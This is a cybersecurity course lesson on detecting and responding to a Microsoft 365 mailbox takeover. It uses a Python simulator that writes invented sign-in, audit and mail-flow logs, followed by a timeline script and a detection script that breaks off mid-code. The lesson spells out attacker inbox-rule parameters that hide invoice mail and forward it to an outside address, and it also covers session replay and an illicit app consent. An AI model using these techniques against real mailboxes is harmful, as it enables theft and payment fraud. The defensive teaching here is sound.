# Lesson C.17: Microsoft 365 mailbox takeover from the logs

Elective C: Attack and defense pairs · about 105 minutes · status: reviewed · facts checked 2026-12-19

## Why this matters

[Session replay past MFA](C-08_session-replay-past-mfa.md) (Lesson C.8) replayed a stolen session against a lab identity provider and stopped there: the attacker was in, and the lesson was about the session. In a Microsoft 365 tenant, getting in is only the start. Microsoft's guide to responding to a compromised email account lists what usually follows: inbox rules that forward mail to unknown addresses, rules that move messages into the Notes, Junk Email or RSS Subscriptions folders, mail sent that the user never wrote, and recently added external forwarding. MITRE ATT&CK names the same moves: hiding rules (T1564.008), forwarding rules (T1114.003), and stealing an application access token through a consent the user grants (T1528). ATT&CK's page on forwarding rules adds the part that makes them dangerous: they can keep giving the attacker the victim's mail after the password has been reset.

Each of those steps lands in a different log. The sign-in is in the Microsoft Entra sign-in log, the consent in the Entra audit log, the rules and the mail reading in the Microsoft 365 unified audit log, and the forwarded mail in mail flow. A defender who reads one of them sees one piece. This lesson works a whole takeover, from the phishing proxy to the consent, across all four, writes a detection for each step, closes every door Microsoft's guide names, and tests what the controls do and do not stop.

Nothing here needs a Microsoft tenant, an account or a trial. The tenant is a short Python model, `m365sim.py`, that writes made-up records shaped like Microsoft's published log schemas, with the field names from Microsoft Learn's table and schema references. It is a teaching model, not Microsoft 365: it shows where each step is recorded and what each control changes, and the lesson says where the real service may differ.

## Before you start

This lesson builds on these:

- Entra ID, hybrid identity, and the sign-in and audit logs you read in [Entra ID and hybrid identity](../11_Enterprise_directories/11-06_entra-id.md) (Lesson 11.6): `ResultType`, `IsInteractive`, `ConditionalAccessStatus`, and an audit record that changed a Conditional Access policy.
- The adversary-in-the-middle proxy that relays a password and an MFA answer, the session ID used from two addresses, revocation, and why a passkey refuses a lookalike site, from [Session replay past MFA](C-08_session-replay-past-mfa.md) (Lesson C.8).
- Inbox rules, forwarding, delegated apps and illicit consent grants, from [Mailbox and collaboration risks](../25_Data_email_and_endpoint_security/25-04_mailbox-risks.md) (Lesson 25.4).
- Correlating events from several sources on a shared key, such as a user or a session ID, from [Searching and correlating events](../15_Detection_engineering/15-01_event-search.md) (Lesson 15.1).

Everything runs as your ordinary user in WSL (Python 3, standard library only), in `~/mClab/m365`. No VM, no network, nothing to install. Run the blocks in order: each one uses the files the one before it left.

You read Python in this lesson. [Reading Python and Bash scripts](../03_Linux_fundamentals/03-09_reading-python-and-bash-scripts.md) (Lesson 3.9) shows how.

## What you'll be able to do

- Name the log that records each step of a Microsoft 365 mailbox takeover (sign-in, session replay, inbox rules, mail reading, app consent, forwarding) and the fields that tie them together.
- Read a takeover from four logs as one timeline, and tell the attacker's records from the user's own on the same account.
- Write detections for a replayed session, hiding and forwarding rules, risky consent, and mail read from a new address, and check that an ordinary week raises none of them.
- Put the money first, then close every door in order (account, sessions, MFA methods, consent grants, rules), look for the same attacker in other accounts, set the two tenant controls, and show which steps of a second attack they stop and which they only make visible.
- Follow a consented app through the Microsoft Graph activity logs, join its requests to the sign-ins that issued its tokens, and say when its access really ended.

## Following a mailbox takeover through the sign-in, audit and mailbox logs

### The problem

On December 8, 2026 at 10:41 UTC, Jordan Lee (`jlee`) in Northstar's security team, who also handles the team's supplier invoices, signs in to what looks like the Microsoft sign-in page, from a link in a message about a shared invoice. Their authenticator app asks them to approve, and they do. Nothing seems wrong. Early the next morning, December 9, a supplier phones: the payment Northstar promised them for the day before never arrived. Finance says it did pay, on December 8, to the new bank details Jordan had just emailed them. Jordan never sent bank details, the supplier never changed theirs, and the supplier's latest emails about the payment are nowhere in Jordan's inbox. So Northstar's money went to somebody else's account. The security lead wants the whole story, from the logs. The money can't wait for the story: the response in the next section starts with it.

### Four logs, one account

**The Microsoft Entra sign-in log.** Every sign-in, with the `SigninLogs` columns you met in [Entra ID and hybrid identity](../11_Enterprise_directories/11-06_entra-id.md) (Lesson 11.6): who, from which address and country, which app, `ResultType` (0 for success, an error code otherwise), and `IsInteractive`. Microsoft's table reference says an interactive sign-in is one where the user provides a factor, and a non-interactive one is where a client signs in on the user's behalf with a token or code the user already has. That is exactly what a replayed session looks like. The column that ties a replay to its theft is `SessionId`: the same session from two addresses is [Session replay past MFA](C-08_session-replay-past-mfa.md) (Lesson C.8)'s signal, in Microsoft's field name.

**The Microsoft Entra audit log.** Changes to the directory: users, groups, roles, policies and applications. Microsoft's audit activity reference lists "Consent to application" and "Add delegated permission grant" under application management. A user who approves an app's request for access to their mailbox appears here, with the app's name and the permissions it got.

**The unified audit log.** The **unified audit log** holds the Microsoft 365 services' own audit records, searched in Microsoft Purview or read through the Office 365 Management Activity API. Every record shares a common schema: `CreationTime` in UTC, `RecordType`, `Workload` (the service), `Operation`, `UserId`, `ClientIP` and `ResultStatus`. Three kinds of record matter here:

- `RecordType` 1, Exchange admin, records cmdlets run against Exchange. The schema says that for Exchange admin activity, `Operation` is the name of the cmdlet that was run, and `Parameters` holds the name and value of every parameter used with it. An inbox rule made in Outlook on the web is a `New-InboxRule` record, and its parameters show exactly what the rule does. Purview's activity list adds `Set-InboxRule` for a changed rule, and `UpdateInboxRules` for a rule made or changed from the Outlook client.
- `RecordType` 50 holds `MailItemsAccessed`, the mailbox auditing action that records mail being read. Microsoft's investigation guide says it is part of Audit (Standard) and on by default for users with an Office 365 or Microsoft 365 E3 or E5 license. It covers both protocols that sync whole folders and protocols that open single messages, which Microsoft calls bind. Binds within a two-minute interval are combined into one record with an `OperationCount`, and every record carries the `ClientIPAddress` and `SessionId` the reading came from. The page says it covers all mail protocols, REST among them.
- `Send` is the mailbox auditing action for a message that was sent, replied to or forwarded. Microsoft's mailbox auditing page lists it among the actions logged by default when the owner sends. The model writes no `Send` record, but in a real tenant it is the first one to look for when money is involved.

What is logged depends on the license and on the mailbox's own audit settings. An administrator checks those with `Get-OrganizationConfig | Format-List AuditDisabled` (False means on) and `Get-Mailbox <mailbox> | Format-List DefaultAuditSet`.

Microsoft's audit activity page says mailbox audit records are kept for 180 days by default, and that Exchange admin logging leaves out cmdlets that only read, such as `Get-` and `Search-` cmdlets. So an attacker who lists the rules learns what's there without leaving a record of it; only the change is logged.

**Mail flow.** What happened to each message: delivered, forwarded, bounced. Microsoft's page on external forwarding gives the bounce text a blocked forward produces: "5.7.520 Access denied, Your organization does not allow external forwarding." The model writes one line per forwarded message into `mailflow.log`; it is the one file here that isn't shaped like a Microsoft schema.

**The rules an attacker leaves.** An **email hiding rule** is an inbox rule an attacker makes to keep the user from seeing certain mail, ATT&CK's T1564.008: it moves messages to a folder nobody opens, marks them read, or deletes them, usually filtered on keywords. Here the keywords are about money, so the supplier's questions never reach Jordan while the attacker answers them. `New-InboxRule`'s documentation gives the parameters such a rule uses: `-SubjectOrBodyContainsWords`, `-MoveToFolder`, `-MarkAsRead`, `-DeleteMessage` and `-StopProcessingRules`, which stops any later rule from acting on the message. A forwarding rule, T1114.003, uses `-ForwardTo`, `-RedirectTo` or `-ForwardAsAttachmentTo`. Whether a forward to an outside address actually leaves the tenant depends on the outbound spam policy's automatic forwarding setting: Automatic (system-controlled, which Microsoft says has meant Off for new organizations since 2021 but may still be On for older ones), On, or Off.

![Four logs for one account: the Entra sign-in log, where SessionId ties a replay to its theft, the Entra audit log of consents and grants, the unified audit log with inbox rule cmdlets and MailItemsAccessed, and mail flow. Read-only cmdlets aren't logged, so only changes leave a record.](assets/c-17-four-logs.svg)

### Worked example: the tenant and the attack

`m365sim.py` keeps the tenant's settings in `tenant.json` and appends records to four files. `reset` writes an ordinary week for Jordan, December 1 to 7: a sign-in each morning from the office (`192.0.2.10`, or `192.0.2.77` from home on Sunday the 6th), their own mail reading, one rule they made themselves that files newsletters, and one app they consented to, the company's expenses app from a verified publisher. Northstar's forwarding setting starts at On, because someone set it years ago for a shared mailbox and nobody turned it off. `attack --day` then runs the six steps against whatever the settings are on that day.

**Linux**

```bash
# Make the lab folder and move into it
mkdir -p ~/mClab/m365 && cd ~/mClab/m365
# Write m365sim.py: a teaching model of one Microsoft 365 tenant's logs, not Microsoft 365 (nothing here talks to a network)
cat > m365sim.py <<'PY'
#!/usr/bin/env python3
"""A teaching model of one tenant's logs during a mailbox takeover. Made-up data, shaped like Microsoft's log schemas.
  m365sim.py reset                       start over: a week of ordinary logs (December 1 to 7, 2026)
  m365sim.py attack --day YYYY-MM-DD     the takeover, run against the tenant's settings on that day
  m365sim.py attack --day D --variant    the same, but the hiding rule edits an existing rule (Set-InboxRule)
  m365sim.py replay --day YYYY-MM-DD     the attacker reuses the session stolen in the first attack
  m365sim.py set forwarding Automatic|On|Off, set consent all|verified, set mfa app|passkey
  m365sim.py disable USER, revoke USER, mfa-methods USER, remove-grant APP, remove-rules USER, reset-password USER,
             enable USER, status
"""
import json
import sys

USER, OFFICE, HOME = "jlee@northstar.test", "192.0.2.10", "192.0.2.77"
PROXY, ATTACKER = "203.0.113.80", "198.51.100.23"         # the phishing proxy, and the address that replays the session
STOLEN = "6f1c2d8e-0a41-4c77-9b2e-5d0e9a1b7c33"           # the session ID the proxy captures in the first attack
LOGS = ["signins.jsonl", "audit.jsonl", "ual.jsonl", "mailflow.log"]

def load():
    return json.load(open("tenant.json"))

def save(t):
    json.dump(t, open("tenant.json", "w"), indent=1)

def write(name, rec):
    with open(name, "a") as f:
        f.write((rec if isinstance(rec, str) else json.dumps(rec)) + "\n")

def signin(time, ip, loc, interactive, result, session, app="Office 365 Exchange Online", req="multiFactorAuthentication", ca="success"):
    write("signins.jsonl", {"TimeGenerated": time, "UserPrincipalName": USER, "AppDisplayName": app, "IPAddress": ip,
                            "Location": loc, "ClientAppUsed": "Browser", "IsInteractive": interactive, "ResultType": result,
                            "ConditionalAccessStatus": ca, "AuthenticationRequirement": req, "SessionId": session})

def entra_audit(time, activity, target, details):
    write("audit.jsonl", {"ActivityDateTime": time, "ActivityDisplayName": activity, "LoggedByService": "Core Directory",
                          "InitiatedBy": USER, "TargetResources": target, "Result": "success", "AdditionalDetails": details})

def inbox_rule(time, ip, op, params):
    write("ual.jsonl", {"CreationTime": time, "RecordType": 1, "Workload": "Exchange", "Operation": op, "UserId": USER,
                        "ClientIP": ip, "ResultStatus": "True", "ObjectId": USER + "\\" + params["Name"],
                        "Parameters": [{"Name": k, "Value": v} for k, v in params.items()]})

def mail_read(time, ip, session, count):
    write("ual.jsonl", {"CreationTime": time, "RecordType": 50, "Workload": "Exchange", "Operation": "MailItemsAccessed",
                        "UserId": USER, "ClientIPAddress": ip, "SessionId": session, "LogonType": 0, "OperationCount": count,
                        "OperationProperties": [{"Name": "MailAccessType", "Value": "Bind"}]})

def reset():
    for name in LOGS:
        open(name, "w").close()
    save({"forwarding": "On", "consent": "all", "mfa": "app", "enabled": True, "revoked": [], "rules": [], "grants": [], "sessions": []})
    t = load()
    for d in range(1, 8):
        day = f"2026-12-0{d}"
        ip = HOME if d == 6 else OFFICE                      # Sunday from home, the other days from the office
        session = f"0000000{d}-1111-2222-3333-444444444444"
        signin(f"{day}T08:0{d}:12Z", ip, "US", True, "0", session, app="Outlook")
        mail_read(f"{day}T08:3{d}:40Z", ip, session, 12 + d)
    inbox_rule("2026-12-03T09:15:20Z", OFFICE, "New-InboxRule", {"Name": "Newsletters", "SubjectOrBodyContainsWords": "newsletter",
               "MoveToFolder": "Newsletters"})
    entra_audit("2026-12-02T13:40:05Z", "Consent to application", "Northstar Expenses",
                "publisher: verified; permissions: User.Read; consent type: Principal")
    t["rules"], t["grants"] = ["Newsletters"], ["Northstar Expenses"]
    save(t)
    print("Tenant reset: a week of ordinary logs for", USER)

def attack(day, variant):
    t = load()
    print(f"Attack on {day}:")
    if not t["enabled"]:
        return print("  1 sign-in through the proxy: refused, the account is disabled (the model writes no record)")
    # Step 1: the user signs in through the attacker's proxy; it relays the password and the MFA answer (Lesson C.8)
    if t["mfa"] == "passkey":
        signin(f"{day}T10:41:07Z", PROXY, "NL", True, "50074", "", req="multiFactorAuthentication", ca="failure")
        print("  1 sign-in through the proxy: refused, the passkey only answers the real sign-in site, so MFA is not done (50074)")
        return
    session = STOLEN if day == "2026-12-08" else f"{day[-2:]}0a9e7d-5b2c-4f10-8d6e-1c3b5a7f9e20"
    signin(f"{day}T10:41:07Z", PROXY, "NL", True, "0", session)
    print(f"  1 sign-in through the proxy: success with MFA, session {session}")
    t["sessions"].append(session)
    # Step 2: the attacker replays the stolen session from another address
    signin(f"{day}T10:44:52Z", ATTACKER, "NL", False, "0", session)
    print(f"  2 session replayed from {ATTACKER}: success (non-interactive)")
    # Step 3: a rule that hides replies about money; Step 4: a rule that forwards mail out
    if variant:
        inbox_rule(f"{day}T10:47:30Z", ATTACKER, "Set-InboxRule", {"Name": "Newsletters",
                   "SubjectOrBodyContainsWords": "invoice;payment;wire", "DeleteMessage": "True"})
        print("  3 the Newsletters rule edited to delete mail about invoices, payments and wires")
    else:
        inbox_rule(f"{day}T10:47:30Z", ATTACKER, "New-InboxRule", {"Name": ".", "SubjectOrBodyContainsWords": "invoice;payment;wire",
                   "MoveToFolder": "RSS Subscriptions", "MarkAsRead": "True", "StopProcessingRules": "True"})
        t["rules"].append(".")
        print("  3 hiding rule '.' created: mail about invoices, payments and wires goes to RSS Subscriptions, marked read")
    inbox_rule(f"{day}T10:48:05Z", ATTACKER, "New-InboxRule", {"Name": "..", "ForwardTo": "jlee.archive@mailbox-sync.example"})
    t["rules"].append("..")
    print("  4 forwarding rule '..' created: every message to jlee.archive@mailbox-sync.example")
    # Step 5: read the mailbox
    mail_read(f"{day}T10:52:00Z", ATTACKER, session, 37)
    print("  5 mailbox read: 37 messages opened in two minutes")
    # Step 6: consent to an app, so access lasts after a password reset
    if t["consent"] == "verified":
        print("  6 consent to Mail Sync Helper: refused, users may consent only to apps from verified publishers (no record written)")
    else:
        entra_audit(f"{day}T10:58:12Z", "Consent to application", "Mail Sync Helper",
                    "publisher: unverified; permissions: Mail.Read Mail.Send offline_access; consent type: Principal")
        t["grants"].append("Mail Sync Helper")
        print("  6 consent to Mail Sync Helper: granted (Mail.Read Mail.Send offline_access)")
    # Later that day a vendor's invoice arrives and the forwarding rule fires
    if t["forwarding"] == "On":
        write("mailflow.log", f"{day}T11:20:03Z {USER} message 'Invoice 4471' forwarded to jlee.archive@mailbox-sync.example")
        print("  then 'Invoice 4471' arrives: forwarded to jlee.archive@mailbox-sync.example")
    else:
        write("mailflow.log", f"{day}T11:20:03Z {USER} message 'Invoice 4471' NOT forwarded to jlee.archive@mailbox-sync.example: "
              "5.7.520 Access denied, Your organization does not allow external forwarding.")
        print("  then 'Invoice 4471' arrives: the forward bounces with 5.7.520")
    save(t)

def replay(day):
    t = load()
    if not t["enabled"]:
        return print(f"Replay of {STOLEN} on {day}: refused, the account is disabled (no record written)")
    if STOLEN in t["revoked"]:
        print(f"Replay of {STOLEN} on {day}: refused, the session was revoked (no record written)")
        return
    signin(f"{day}T09:12:44Z", ATTACKER, "NL", False, "0", STOLEN)
    print(f"Replay of {STOLEN} on {day}: success")

def main(a):
    cmd = a[0] if a else ""
    if cmd == "reset":
        return reset()
    t = load()
    if cmd == "attack":
        return attack(a[a.index("--day") + 1], "--variant" in a)
    if cmd == "replay":
        return replay(a[a.index("--day") + 1])
    if cmd == "set" and a[1] in ("forwarding", "consent", "mfa"):
        t[a[1]] = a[2]
        print(f"{a[1]} set to {a[2]}")
    elif cmd in ("disable", "enable"):
        t["enabled"] = cmd == "enable"
        print(f"Account {a[1]} {cmd}d" + ("" if t["enabled"] else ": no new sign-in works until it is enabled again"))
    elif cmd == "mfa-methods":
        print(f"MFA methods of {a[1]}: " + ("passkey (Jordan's laptop)" if t["mfa"] == "passkey" else "authenticator app (Jordan's phone)"))
    elif cmd == "revoke":
        t["revoked"] += t["sessions"]
        t["sessions"] = []
        print(f"Sessions and refresh tokens of {a[1]} revoked: {', '.join(t['revoked'])}")
    elif cmd == "reset-password":
        print(f"Password of {a[1]} reset (rules and app grants are not touched by this)")
    elif cmd == "remove-rules":
        gone = [r for r in t["rules"] if r != "Newsletters"]
        t["rules"] = [r for r in t["rules"] if r == "Newsletters"]
        print(f"Inbox rules removed from {a[1]}: {', '.join(gone) or 'none'}")
    elif cmd == "remove-grant":
        t["grants"].remove(a[1])
        print(f"Consent grant removed: {a[1]}")
    elif cmd == "status":
        print(json.dumps({k: t[k] for k in ("forwarding", "consent", "mfa", "rules", "grants")}))
    else:
        sys.exit(__doc__)
    save(t)

main(sys.argv[1:])
PY
# Start over with a week of ordinary logs
python3 m365sim.py reset
# Run the takeover on December 8
python3 m365sim.py attack --day 2026-12-08
# Count the records each log now holds
wc -l signins.jsonl audit.jsonl ual.jsonl mailflow.log
```

Expected result:

```text
Tenant reset: a week of ordinary logs for jlee@northstar.test
Attack on 2026-12-08:
  1 sign-in through the proxy: success with MFA, session 6f1c2d8e-0a41-4c77-9b2e-5d0e9a1b7c33
  2 session replayed from 198.51.100.23: success (non-interactive)
  3 hiding rule '.' created: mail about invoices, payments and wires goes to RSS Subscriptions, marked read
  4 forwarding rule '..' created: every message to jlee.archive@mailbox-sync.example
  5 mailbox read: 37 messages opened in two minutes
  6 consent to Mail Sync Helper: granted (Mail.Read Mail.Send offline_access)
  then 'Invoice 4471' arrives: forwarded to jlee.archive@mailbox-sync.example
   9 signins.jsonl
   2 audit.jsonl
  11 ual.jsonl
   1 mailflow.log
  23 total
```

The addresses are from the ranges set aside for documentation (`192.0.2.0/24`, `198.51.100.0/24` and `203.0.113.0/24`), so nothing here can point at a real network. Step 1 is the proxy from [Session replay past MFA](C-08_session-replay-past-mfa.md) (Lesson C.8): Jordan typed their password and approved the push on the attacker's page, which passed both to Microsoft and kept the session. Every step after it used that session.

### Worked example: one timeline

`trail.py` reads all four files and prints one day's records, oldest first, one line each, labeled with the log it came from. The second run is an ordinary day, for comparison.

**Linux**

```bash
# Work in the lab folder
cd ~/mClab/m365
# Write trail.py: one timeline from the sign-in log, the Entra audit log, the unified audit log and the mail flow log
cat > trail.py <<'PY'
#!/usr/bin/env python3
"""Print every record for one day from the four logs, oldest first, one line each, labeled with its log."""
import json
import sys

day = sys.argv[1]                                       # for example 2026-12-08
rows = []
for r in map(json.loads, open("signins.jsonl")):
    kind = "interactive" if r["IsInteractive"] else "non-interactive"
    rows.append((r["TimeGenerated"], "SIGN-IN", f"{r['IPAddress']:14} {r['ResultType']:>5} {kind:15} session {(r['SessionId'] or '-')[:8]}"))
for r in map(json.loads, open("audit.jsonl")):
    rows.append((r["ActivityDateTime"], "ENTRA AUDIT", f"{r['ActivityDisplayName']}: {r['TargetResources']} ({r['AdditionalDetails']})"))
for r in map(json.loads, open("ual.jsonl")):
    if r["RecordType"] == 50:
        rows.append((r["CreationTime"], "UAL 50", f"{r['ClientIPAddress']:14} MailItemsAccessed x{r['OperationCount']} session {r['SessionId'][:8]}"))
    else:
        params = " ".join(f"-{p['Name']} {p['Value']}" for p in r["Parameters"])
        rows.append((r["CreationTime"], f"UAL {r['RecordType']}", f"{r['ClientIP']:14} {r['Operation']} {params}"))
for line in open("mailflow.log"):
    rows.append((line.split()[0], "MAIL FLOW", line.split(" ", 2)[2].strip()))
for t, log, text in sorted(rows):
    if t.startswith(day):
        print(f"{t[11:19]} {log:11} {text}")
PY
# The takeover day
python3 trail.py 2026-12-08
# An ordinary day, for comparison
python3 trail.py 2026-12-03
```

Expected result:

```text
10:41:07 SIGN-IN     203.0.113.80       0 interactive     session 6f1c2d8e
10:44:52 SIGN-IN     198.51.100.23      0 non-interactive session 6f1c2d8e
10:47:30 UAL 1       198.51.100.23  New-InboxRule -Name . -SubjectOrBodyContainsWords invoice;payment;wire -MoveToFolder RSS Subscriptions -MarkAsRead True -StopProcessingRules True
10:48:05 UAL 1       198.51.100.23  New-InboxRule -Name .. -ForwardTo jlee.archive@mailbox-sync.example
10:52:00 UAL 50      198.51.100.23  MailItemsAccessed x37 session 6f1c2d8e
10:58:12 ENTRA AUDIT Consent to application: Mail Sync Helper (publisher: unverified; permissions: Mail.Read Mail.Send offline_access; consent type: Principal)
11:20:03 MAIL FLOW   message 'Invoice 4471' forwarded to jlee.archive@mailbox-sync.example
08:03:12 SIGN-IN     192.0.2.10         0 interactive     session 00000003
08:33:40 UAL 50      192.0.2.10     MailItemsAccessed x15 session 00000003
09:15:20 UAL 1       192.0.2.10     New-InboxRule -Name Newsletters -SubjectOrBodyContainsWords newsletter -MoveToFolder Newsletters
```

Read December 8 line by line, and tie each record to the one before it.

- **10:41:07, sign-in log.** An interactive success with MFA from `203.0.113.80`, an address Jordan has never used. On its own it looks like Jordan. `ConditionalAccessStatus` is success: the policy asked for MFA and got it, because the proxy relayed it.
- **10:44:52, sign-in log.** The same session ID, `6f1c2d8e`, from `198.51.100.23`, non-interactive. Nobody typed anything; a client presented the session. One session from two addresses within four minutes is the replay.
- **10:47:30 and 10:48:05, unified audit log, record type 1.** Two `New-InboxRule` records from `198.51.100.23`. The first is the hiding rule: anything about invoices, payments or wires goes to RSS Subscriptions, marked read, and no later rule touches it. The second forwards everything to an address outside the company. The rule names, `.` and `..`, are chosen to be easy to overlook in a list.
- **10:52:00, record type 50.** `MailItemsAccessed`, 37 messages opened within two minutes, from the attacker's address, in the stolen session. Microsoft's guide says to assume that more mail was seen than the records show, and that a sync record means every item in the folder.
- **10:58:12, Entra audit log.** Jordan's account consented to "Mail Sync Helper", an app from an unverified publisher, for `Mail.Read`, `Mail.Send` and `offline_access`. Consent type Principal means it covers one user's data, not the tenant's. With `offline_access` the app can get refresh tokens, so it keeps reading mail without Jordan, the session or their password; ATT&CK's T1528 says such a token can give long-term access.
- **11:20:03, mail flow.** A supplier's invoice arrives, and the forwarding rule sends it out. (The lesson's model does not act out rule order. In a real mailbox the hiding rule above would stop this message first, unless the forwarding rule stood before it.) The supplier's next message about the payment would go to RSS Subscriptions, unread, where Jordan would never look.

December 3 is what normal looks like on this account: a sign-in from the office, reading in the same session, and Jordan's own newsletters rule, made from the office address, moving mail to a folder named after it, without marking it read.

The fields that tie the day together are the account, the session ID and the address. The sign-in log and `MailItemsAccessed` both carry the session ID; the rules carry the address. Microsoft's schema page says the mailbox `SessionId` helps tell an attacker's actions from day-to-day activity on the same account, which is what it did here: every record after 10:44 is in a session that started at the proxy.

### Check your understanding

1. Which two sign-in log records, and which field in them, show that the session was replayed?
2. The hiding rule moved mail to RSS Subscriptions and marked it read. Why does it also set `StopProcessingRules`?
3. Why does the consent to "Mail Sync Helper" matter even after Jordan's password is changed and their sessions are revoked?

## Detecting the takeover and closing every door it opened

### The problem

The timeline is a story told after the fact. The security lead wants two things for next time: detections that would have fired on December 8, each tied to one step, that stay quiet on an ordinary week; and a response that goes after the money first and then removes everything the attacker left, in an order that doesn't let them back in halfway through. The response must be tested, not assumed: a second attack against the cleaned-up tenant shows what each control really does.

### What to watch, and the order to close it

One rule per step. Each uses only fields the logs above carry.

- **A session from two addresses.** The same `SessionId` with successful sign-ins from more than one address. It can fire for a user whose address changes mid-session, for example on a phone moving between networks, so it needs a look, not an automatic lockout.
- **Hiding rules.** `New-InboxRule`, `Set-InboxRule` or `UpdateInboxRules` that moves mail to Notes, Junk Email or RSS Subscriptions, deletes it, or marks it read. Microsoft's response guide names those three folders as signs of a compromise. Watch `Set-InboxRule` too: changing an innocent rule the user already has is as good as a new one.
- **Forwarding out.** Any rule whose `ForwardTo`, `RedirectTo` or `ForwardAsAttachmentTo` names an address outside the organization's domains.
- **Risky consent.** "Consent to application" where the app's publisher is unverified, or where the permissions include one of the families Microsoft's consent investigation playbook says attackers misuse: `Mail.*`, `Files.*`, `Contacts.*`, `MailboxSettings.*`, `Notes.*` and `People.*`. The playbook says a combination of the first six root permissions it lists is used in 99% of consent phishing attacks.
- **Mail read from a new address.** `MailItemsAccessed` from an address the user never signed in from interactively. A replayed session is made somewhere else, so its reading comes from an address the sign-in log only shows as non-interactive.
- **The right password, then MFA not done.** `ResultType` 50074 or 50076 from an unfamiliar address, as in [Entra ID and hybrid identity](../11_Enterprise_directories/11-06_entra-id.md) (Lesson 11.6): someone has the password. After a reset, this is how you learn that it was phished again.

Then the response. It starts with a step that isn't in Microsoft's guide, because that guide ends at the account.

**Step 0. Stop the money.** A transfer gets harder to call back with every hour. Use the phone, not email: the attacker reads this mailbox. The analyst raises the alarm and brings the evidence; finance and the owner of the payment act.

- **Hold.** Finance stops every open payment to this supplier, and every payment whose bank details changed since the first bad sign-in, December 8 at 10:41.
- **Call the bank.** Finance calls Northstar's own bank at once and asks it to recall the payment. The FBI's page on this fraud puts the bank first, "as soon as fraud is recognized", and then a report to the police (in the US, ic3.gov).
- **Call the supplier** on a number already on file, never one from an email ([Social engineering and phishing](../12_Threats_attacks_and_threat_modeling/12-01_phishing.md) (Lesson 12.1)). Confirm the real bank details, and warn them that mail from Jordan may be false.
- **Search.** Find every payment and every message about bank details since 10:41 on December 8, sent from this mailbox or to it. One false message was reported; there may be more.
- **Keep copies** of the message, the payment record and the times of the calls. They are evidence.

Then, or at the same time if there are enough people, the account. Microsoft's guide to a compromised email account gives the steps, and the order matters. First save what you are about to change: export the four logs, the list of inbox rules with their actions (hidden ones too), the MFA methods and the consent grants. It takes minutes. Don't let it hold up the calls or step 1.

1. **Disable the account.** The guide prefers this and highly recommends it until the investigation is complete. If that can't be done, its next best step is a new password. For a synchronized account, it says to reset the password in on-premises AD, twice. Disable the account there too: Microsoft's page on revoking access starts with that. Users must also delete their app passwords and make new ones.
2. **Revoke the sessions.** `Revoke-MgUserSignInSession` ends the user's sessions and invalidates their refresh tokens. Do this after a reset too: don't count on a new password to end every session.
3. **Review the MFA methods.** An attacker in the account may have added a phone or an app of their own. Ask the user which ones are theirs and remove the rest. Look at the devices registered for the account as well, and disable any the user doesn't know.
4. **Remove consent grants the user didn't mean to give.** The guide says to review the applications with user consent and remove or revoke them. Microsoft's user consent page adds that changing the consent setting affects only future consent: grants already given stay until someone removes them.
5. **Review admin roles**, in case the account had any.
6. **Remove forwarding and rules.** The guide gives `Get-Mailbox` for forwarding set on the mailbox and `Get-InboxRule -IncludeHidden` for rules, looking at `RedirectTo`, `ForwardTo` and `ForwardAsAttachmentTo`. ATT&CK's page warns that rules can be hidden from Outlook and most admin tools, which is why the guide asks for hidden rules too.
7. **Look past Jordan.** This step is the course's own; the guide follows one account. First block the app for everyone: under Enterprise applications, set **Enabled for users to sign-in?** to **No**. Microsoft says that prevents all tokens from being issued for that application. Tokens it already has may work until they expire, about an hour. Jordan noticed because a supplier phoned. Others may not have noticed. Search the whole tenant for every sign this case left:
    - all users' sign-ins, for both attacker addresses and the app's server;
    - the Entra audit log, for other consents to the same `AppId`;
    - all inbox rules and the mail flow, for `mailbox-sync.example`;
    - all mailboxes, for the message with the link, as [Mailbox and collaboration risks](../25_Data_email_and_endpoint_security/25-04_mailbox-risks.md) (Lesson 25.4) did. Save a copy before you remove it.

    Every hit gets steps 0 to 6.

**Open the account last.** When the case is clear, give it a new password first, then enable it. The guide says not to email the password, because the attacker may be reading the mailbox. Say it by phone or in person.

Two tenant settings take away whole steps. Setting automatic external forwarding to Off in the outbound spam policy makes a forwarding rule to an outside address bounce with 5.7.520 instead of delivering; internal forwarding is unaffected. Microsoft's consent page says that by default users can consent to apps for permissions that don't need an administrator, for example access to their own mailbox, and recommends allowing user consent only for apps from a **verified publisher**: Microsoft's publisher verification page says that means the organization publishing the app has been verified as authentic by Microsoft, and the consent prompt shows a blue verified badge. Neither setting stops the sign-in, the hiding rule or the mail reading.

### Worked example: the detection

`takeover.py` holds the six rules. Run with no argument it reads everything, the ordinary week included, which is the test that it stays quiet on normal activity.

**Linux**

```bash
# Work in the lab folder
cd ~/mClab/m365
# Write takeover.py: six rules over the logs, each tied to one step of the takeover
cat > takeover.py <<'PY'
#!/usr/bin/env python3
"""Flag a mailbox takeover in the logs. Optional argument: only report records on or after this date (YYYY-MM-DD)."""
import json
import sys

since = sys.argv[1] if len(sys.argv) > 1 else "0000"
HOME_DOMAIN = "@northstar.test"
HIDDEN_FOLDERS = {"RSS Subscriptions", "Notes", "Junk Email"}   # folders Microsoft names as signs of a compromise
RISKY = ("Mail.", "Files.", "Contacts.", "MailboxSettings.", "Notes.", "People.")   # root permissions misused in consent phishing
signins = [json.loads(x) for x in open("signins.jsonl")]
audit = [json.loads(x) for x in open("audit.jsonl")]
ual = [json.loads(x) for x in open("ual.jsonl")]
alerts = []

# Rule 1: one session ID used from two or more addresses (a stolen session, replayed)
addresses = {}
for r in signins:
    if r["ResultType"] == "0" and r["SessionId"]:
        addresses.setdefault(r["SessionId"], []).append((r["TimeGenerated"], r["IPAddress"]))
for session, seen in addresses.items():
    ips = sorted({ip for _t, ip in seen})
    if len(ips) > 1 and max(seen)[0] >= since:
        alerts.append((min(seen)[0], "SESSION", f"session {session[:8]} used from {', '.join(ips)}"))
# Rule 2 and 3: inbox rules that hide mail, or send it outside the organization
for r in ual:
    if r["Operation"] in ("New-InboxRule", "Set-InboxRule", "UpdateInboxRules") and r["CreationTime"] >= since:
        p = {x["Name"]: x["Value"] for x in r.get("Parameters", [])}
        hides = p.get("MoveToFolder") in HIDDEN_FOLDERS or p.get("DeleteMessage") == "True" or p.get("MarkAsRead") == "True"
        if hides:
            what = " ".join(f"-{k} {v}" for k, v in p.items() if k != "Name")
            alerts.append((r["CreationTime"], "HIDING RULE", f"{r['Operation']} '{p.get('Name')}' from {r['ClientIP']}: {what}"))
        for key in ("ForwardTo", "RedirectTo", "ForwardAsAttachmentTo"):
            if key in p and HOME_DOMAIN not in p[key]:
                alerts.append((r["CreationTime"], "FORWARD OUT", f"{r['Operation']} '{p.get('Name')}' {key} {p[key]} from {r['ClientIP']}"))
# Rule 4: consent to an app with mailbox or file permissions, or from an unverified publisher
for r in audit:
